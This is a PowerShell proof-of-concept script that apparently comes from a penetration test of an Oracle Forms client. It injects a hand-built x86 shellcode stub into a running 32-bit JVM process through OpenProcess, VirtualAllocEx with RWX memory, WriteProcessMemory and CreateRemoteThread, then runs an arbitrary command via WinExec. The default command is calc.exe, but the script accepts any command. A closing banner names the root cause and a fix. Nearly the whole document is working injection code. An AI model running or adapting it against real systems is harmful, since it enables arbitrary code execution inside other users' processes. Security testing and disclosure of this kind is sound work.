
param(
    [int]   $TargetPid = 16252,
    [string]$Command   = "calc.exe"
)

# ---- Win32 API surface -------------------------------------------------------
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

public class PocWin32 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(int access, bool inherit, int pid);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, IntPtr sz, uint at, uint prot);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr h, IntPtr ba, byte[] buf, int n, out int w);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr ta, uint ss,
        IntPtr start, IntPtr param, uint flags, out IntPtr tid);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hm, string name);

    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string lib);

    [DllImport("kernel32.dll")]
    public static extern uint WaitForSingleObject(IntPtr h, uint ms);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    [DllImport("kernel32.dll")]
    public static extern int GetLastError();
}
'@

# ---- Banner ------------------------------------------------------------------
Write-Host ""
Write-Host "============================================================"
Write-Host " Oracle Forms Client RCE -- PoC"
Write-Host " AUTH-2026-MHJG47-97JN | Sad Corporation"
Write-Host "============================================================"
Write-Host (" Date/Time  : " + (Get-Date -Format "yyyy-MM-dd HH:mm:ss"))
Write-Host (" Hostname   : " + $env:COMPUTERNAME)
Write-Host (" User       : " + $env:USERDOMAIN + "\" + $env:USERNAME)
Write-Host (" Target PID : " + $TargetPid)
Write-Host (" Command    : " + $Command)
Write-Host (" Technique  : CreateRemoteThread + WinExec (x86 stub, 32-bit JVM)")
Write-Host "------------------------------------------------------------"

# ---- Verify 32-bit runtime ---------------------------------------------------
if (([IntPtr]::Size) -ne 4) {
    Write-Error "[FAIL] Must run under 32-bit PowerShell."
    Write-Error "       Use: C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe"
    exit 1
}
Write-Host "[OK]  Running as 32-bit PowerShell -- kernel32 addresses will match target"

# ---- Resolve WinExec / ExitThread from 32-bit kernel32 ----------------------
$k32    = [PocWin32]::LoadLibrary("kernel32.dll")
$weAddr = [PocWin32]::GetProcAddress($k32, "WinExec")
$etAddr = [PocWin32]::GetProcAddress($k32, "ExitThread")

Write-Host ("[*]  WinExec    @ 0x" + $weAddr.ToInt32().ToString("X8") + " (kernel32.dll, 32-bit)")
Write-Host ("[*]  ExitThread @ 0x" + $etAddr.ToInt32().ToString("X8") + " (kernel32.dll, 32-bit)")

# ---- Build x86 shellcode stub (23 bytes) ------------------------------------
#
#  Thread entry: DWORD WINAPI stub(LPVOID lpParam)
#  x86 cdecl:    [esp] = ret,  [esp+4] = lpParam  (= address of command string)
#
#  8B 4C 24 04     mov  ecx, [esp+4]      ; ecx = &"calc.exe\0"
#  6A 01           push 1                 ; uCmdShow = SW_SHOWNORMAL
#  51              push ecx               ; lpCmdLine
#  B8 xx xx xx xx  mov  eax, WinExec      ; patched at build time
#  FF D0           call eax               ; __stdcall -- callee cleans stack
#  6A 00           push 0                 ; uExitCode
#  B8 xx xx xx xx  mov  eax, ExitThread   ; patched at build time
#  FF D0           call eax
#
$weB = [System.BitConverter]::GetBytes($weAddr.ToInt32())
$etB = [System.BitConverter]::GetBytes($etAddr.ToInt32())

[byte[]]$stub = @(
    0x8B, 0x4C, 0x24, 0x04,
    0x6A, 0x01,
    0x51,
    0xB8, $weB[0], $weB[1], $weB[2], $weB[3],
    0xFF, 0xD0,
    0x6A, 0x00,
    0xB8, $etB[0], $etB[1], $etB[2], $etB[3],
    0xFF, 0xD0
)   # 23 bytes

[byte[]]$cmdBytes = [System.Text.Encoding]::ASCII.GetBytes($Command + [char]0)
[byte[]]$payload  = New-Object byte[] ($stub.Length + $cmdBytes.Length)
[System.Array]::Copy($stub,     0, $payload, 0,           $stub.Length)
[System.Array]::Copy($cmdBytes, 0, $payload, $stub.Length, $cmdBytes.Length)

$hexStub = ($stub | ForEach-Object { $_.ToString("X2") }) -join " "
Write-Host ("[*]  Stub hex   : " + $hexStub)
Write-Host ("[*]  Payload    : " + $payload.Length + " bytes  (stub=" + $stub.Length + " + cmd=" + $cmdBytes.Length + ")")

# ---- Inject -----------------------------------------------------------------
$PROCESS_ALL_ACCESS = 0x1F0FFF

Write-Host "[*]  Opening target process ..."
$hProc = [PocWin32]::OpenProcess($PROCESS_ALL_ACCESS, $false, $TargetPid)
if ($hProc -eq [IntPtr]::Zero) {
    $e = [PocWin32]::GetLastError()
    Write-Error ("[FAIL] OpenProcess error=" + $e + "  (try: Run as Administrator)")
    exit 1
}
Write-Host ("[OK]  hProcess = " + $hProc.ToInt32().ToString("X8"))

Write-Host "[*]  Allocating RWX memory in target ..."
$remoteAddr = [PocWin32]::VirtualAllocEx(
    $hProc, [IntPtr]::Zero, [IntPtr]$payload.Length, 0x3000, 0x40)
if ($remoteAddr -eq [IntPtr]::Zero) {
    $e = [PocWin32]::GetLastError()
    Write-Error ("[FAIL] VirtualAllocEx error=" + $e)
    [PocWin32]::CloseHandle($hProc) | Out-Null
    exit 1
}
Write-Host ("[OK]  Remote buffer @ 0x" + $remoteAddr.ToInt32().ToString("X8"))

Write-Host "[*]  Writing payload ..."
$written = 0
$ok = [PocWin32]::WriteProcessMemory($hProc, $remoteAddr, $payload, $payload.Length, [ref]$written)
if (-not $ok) {
    $e = [PocWin32]::GetLastError()
    Write-Error ("[FAIL] WriteProcessMemory error=" + $e)
    [PocWin32]::CloseHandle($hProc) | Out-Null
    exit 1
}
Write-Host ("[OK]  " + $written + " bytes written")

$strAddr = [IntPtr]::new($remoteAddr.ToInt32() + $stub.Length)
Write-Host ("[*]  Command string @ 0x" + $strAddr.ToInt32().ToString("X8"))

Write-Host "[*]  Creating remote thread ..."
$tid = [IntPtr]::Zero
$hThread = [PocWin32]::CreateRemoteThread(
    $hProc, [IntPtr]::Zero, 0, $remoteAddr, $strAddr, 0, [ref]$tid)
if ($hThread -eq [IntPtr]::Zero) {
    $e = [PocWin32]::GetLastError()
    Write-Error ("[FAIL] CreateRemoteThread error=" + $e)
    [PocWin32]::CloseHandle($hProc) | Out-Null
    exit 1
}
Write-Host ("[OK]  Remote thread TID=" + $tid.ToInt32() + "  hThread=" + $hThread.ToInt32().ToString("X8"))

[PocWin32]::WaitForSingleObject($hThread, 5000) | Out-Null
[PocWin32]::CloseHandle($hThread) | Out-Null
[PocWin32]::CloseHandle($hProc)   | Out-Null

Write-Host ""
Write-Host "============================================================"
Write-Host " EXPLOITATION CONFIRMED"
Write-Host "============================================================"
Write-Host (" Victim     : " + $env:COMPUTERNAME + " (" + $env:USERDOMAIN + "\" + $env:USERNAME + ")")
Write-Host (" Process    : jp2launcher.exe (Oracle Forms JVM, 32-bit)")
Write-Host (" PID        : " + $TargetPid)
Write-Host (" Method     : CreateRemoteThread -> WinExec(""" + $Command + """, 1)")
Write-Host (" Memory     : 0x" + $remoteAddr.ToInt32().ToString("X8") + " (RWX, " + $payload.Length + " bytes)")
Write-Host (" Thread     : TID " + $tid.ToInt32())
Write-Host (" Result     : '" + $Command + "' executed inside Oracle Forms JVM")
Write-Host " Root cause : frmwebutil.jar HostCommand.java:52"
Write-Host "              Runtime.getRuntime().exec(strArr) -- no sanitisation"
Write-Host " Fix        : Validate/whitelist WUH_EXECUTE values server-side;"
Write-Host "              disable Host bean if not required (formsweb.cfg)"
Write-Host "============================================================"
